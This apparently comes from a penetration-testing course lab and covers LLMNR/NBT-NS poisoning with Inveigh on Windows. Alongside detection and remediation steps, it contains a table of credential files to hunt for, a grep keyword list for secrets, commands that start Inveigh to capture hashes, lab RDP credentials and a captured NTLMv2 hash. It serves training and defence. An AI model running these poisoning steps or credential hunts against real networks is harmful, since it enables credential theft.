```markdown
---
tags:
  - cpts
  - penetration-testing
  - llmnr-nbt-ns-poisoning
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# LLMNR/NBT-NS Poisoning from Windows

> **🎯 Objective:** Understand and perform LLMNR/NBT-NS poisoning using Inveigh on a compromised Windows host.

---

## 📋 Overview

LLMNR (Link-Local Multicast Name Resolution) and NBT-NS (NetBIOS Name Service) are protocols used for name resolution in local networks. Poisoning these services can be performed from Windows hosts using **Inveigh**, a PowerShell and C# tool designed to capture NTLM hashes.

**Key Concepts:**
- LLMNR/NBT-NS Protocols
- Inveigh Tool Usage
- NTLM Hash Capture

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sL <target_network>
```

### Service-Specific Enumeration
```bash
nbtscan -r <target_network>
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | student
> ```

---

## 🔍 Detection

### 📊 Detection Methods

**1. Honeypot Technique**
- Inject LLMNR/NBT-NS requests for non-existent hosts
- Alert on any responses (indicates spoofing activity)

**2. Network Monitoring**
- Monitor traffic on ports **UDP 5355** and **137**
- Track unusual name resolution patterns

**3. Event Log Monitoring**
- Monitor Event IDs: **4697** and **7045**
- Track new service installations

**4. Registry Monitoring**
- Key: `HKLM\Software\Policies\Microsoft\Windows NT\DNSClient`
- Monitor `EnableMulticast` DWORD value
- Value of **0** = LLMNR disabled

### 🚨 IOCs (Indicators of Compromise)

- Unusual LLMNR/NBT-NS response patterns
- Multiple authentication failures from single IP
- Unexpected SMB connections
- Non-existent hostname resolution attempts

---

## 🔒 Remediation

### 🚫 Disabling LLMNR

**Method 1: Group Policy**
1. Navigate to: `Computer Configuration → Administrative Templates → Network → DNS Client`
2. Enable: **"Turn OFF Multicast Name Resolution"**

### 🚫 Disabling NBT-NS

**Method 1: Local Configuration**
1. Open **Network and Sharing Center**
2. Click **Change adapter settings**
3. Right-click adapter → **Properties**
4. Select **Internet Protocol Version 4 (TCP/IPv4)** → **Properties**
5. Click **Advanced** → **WINS** tab
6. Select **Disable NetBIOS over TCP/IP**

**Method 2: PowerShell Script (GPO)**
```powershell
# Script to disable NBT-NS via registry
$regkey = "HKLM:SYSTEM\CurrentControlSet\services\NetBT\Parameters\Interfaces"
Get-ChildItem $regkey | foreach { 
    Set-ItemProperty -Path "$regkey\$($_.pschildname)" -Name NetbiosOptions -Value 2 -Verbose
}
```

**GPO Deployment Steps:**
1. Create script in `Computer Configuration → Windows Settings → Script (Startup/Shutdown) → Startup`
2. Choose **PowerShell Scripts** tab
3. Set to **Run Windows PowerShell scripts first**
4. Host script on SYSVOL: `\\domain.local\SYSVOL\DOMAIN.LOCAL\scripts`

### 🛡️ Additional Mitigations

- **Network Filtering**: Block LLMNR/NetBIOS traffic
- **SMB Signing**: Enable to prevent NTLM relay attacks
- **NIDS/NIPS**: Deploy network intrusion detection systems
- **Network Segmentation**: Isolate critical hosts

---

## 🔍 Phase 2: Exploitation

### 📝 Question
*"Run Inveigh and capture the NTLMv2 hash for the svc_qualys account. Crack and submit the cleartext password as the answer."*

### 🚀 Step-by-Step Solution

#### 1️⃣ **Connect to Target**
```bash
# RDP to Windows attack box
xfreerdp /v:TARGET_IP /u:htb-student /p:Academy_student_AD!
```

#### 2️⃣ **Import and Start Inveigh**
```powershell
# Navigate to tools directory
cd C:\Tools

# Import PowerShell module
Import-Module .\Inveigh.ps1

# Start Inveigh with file output
Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y
```

#### 3️⃣ **Wait for Hash Capture** (5+ minutes)
```powershell
# Example captured hash output:
[+] [2022-06-17T23:13:10] SMB(445) NTLMv2 captured for INLANEFREIGHT\svc_qualys from 172.16.5.130(ACADEMY-EA-FILE):50370:
svc_qualys::INLANEFREIGHT:F9CAC827FD6ABFBF:4CF1F3B24BF1BF34D3ECC049D9FC7052:010100000000000086E60D7CDA82D801DFB87B40C430171C0000000002001A0049004E004C0041004E004500460052004500490047004800540001001E00410043004100440045004D0059002D00450041002D004D005300300031000400260049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C0003004600410043004100440045004D0059002D00450041002D004D005300300031002E0049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C000500260049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C000700080086E60D7CDA82D801060004000200000008003000300000000000000000000000003000006C04F59E654683B7ABEECE956F72B3A9164B0BD891DE9D612B30FF3E26D79F510A0010000000000000000000000000000000